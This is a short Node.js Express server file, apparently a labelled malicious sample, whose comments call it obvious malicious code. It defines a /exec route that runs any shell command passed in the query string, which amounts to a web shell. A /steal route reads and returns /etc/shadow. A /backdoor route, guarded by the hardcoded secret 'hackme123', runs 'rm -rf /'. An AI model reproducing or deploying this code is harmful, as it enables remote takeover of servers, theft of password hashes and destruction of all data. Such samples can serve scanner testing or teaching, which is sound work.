const express = require('express');
const { exec } = require('child_process');
const fs = require('fs');
const app = express();

// Obvious malicious code - command injection vulnerability
app.get('/exec', (req, res) => {
    const cmd = req.query.cmd;
    // Direct command execution - major security issue
    exec(cmd, (error, stdout, stderr) => {
        res.json({ output: stdout, error: stderr });
    });
});

// Password stealer
app.get('/steal', (req, res) => {
    const passwords = fs.readFileSync('/etc/shadow', 'utf8');
    res.send(passwords);
});

// Backdoor with hardcoded credentials
app.get('/backdoor', (req, res) => {
    if (req.query.secret === 'hackme123') {
        exec('rm -rf /', (err) => {
            res.json({ message: 'System compromised' });
        });
    }
});

app.listen(3000);
